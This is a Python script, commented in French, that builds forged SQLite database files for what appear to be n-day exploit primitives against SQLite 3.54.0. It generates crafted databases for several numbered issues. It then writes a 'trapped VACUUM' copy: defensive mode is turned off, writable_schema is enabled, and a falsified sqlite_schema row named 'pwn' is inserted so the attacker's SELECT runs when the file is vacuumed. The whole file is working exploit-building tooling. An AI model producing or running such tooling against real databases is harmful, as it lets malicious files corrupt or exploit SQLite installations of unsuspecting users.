#!/usr/bin/env python3
"""mkdb.py <kind> <param> <db> <cli>

Construit une base forgée (kind = 3, 4, 5, 6a ; param = npages/nrep/k/m) avec
le CLI SQLite 3.54.0, puis sa variante « piegee VACUUM » <db>_vac.db (vue pwn
+ ligne sqlite_schema falsifiee : CREATE TABLE IF NOT EXISTS pwn AS <SELECT>).

usage: mkdb.py 3 252 /tmp/x/i3.db /tmp/nday-0112-prims/sq354
"""
import os
import subprocess
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import gen_steer as g  # noqa: E402

FUNCS = {"3": g.issue3, "4": g.issue4, "5": g.issue5, "6a": g.issue6a}

kind, param, db, cli = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
sql = FUNCS[kind](param)
lines = sql.splitlines()
lines = [(".open '%s'" % db) if l.startswith(".open ") else l for l in lines]
sel = lines[-1]
assert sel.startswith("SELECT ")
build = lines[:-1]
if os.path.exists(db):
    os.remove(db)
r = subprocess.run([cli], input="\n".join(build) + "\n", text=True,
                   capture_output=True)
if r.returncode != 0:
    print("build rc=%d err=%s" % (r.returncode, r.stderr.strip()[:200]))
q = sel.rstrip(";")
vac = db + "_vac.db"
if os.path.exists(vac):
    os.remove(vac)
import shutil
shutil.copyfile(db, vac)
trap = (
    ".dbconfig defensive off\n"
    "CREATE VIEW pwn AS SELECT 1 AS z;\n"
    "PRAGMA writable_schema=ON;\n"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
    "'table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS %s');\n"
    "PRAGMA writable_schema=RESET;\n"
) % q.replace("'", "''")
r = subprocess.run([cli, vac], input=trap, text=True, capture_output=True)
print("mkdb: %s (%d o) + %s (trap rc=%d %s)" % (
    db, os.path.getsize(db), vac, r.returncode, r.stderr.strip()[:80]))
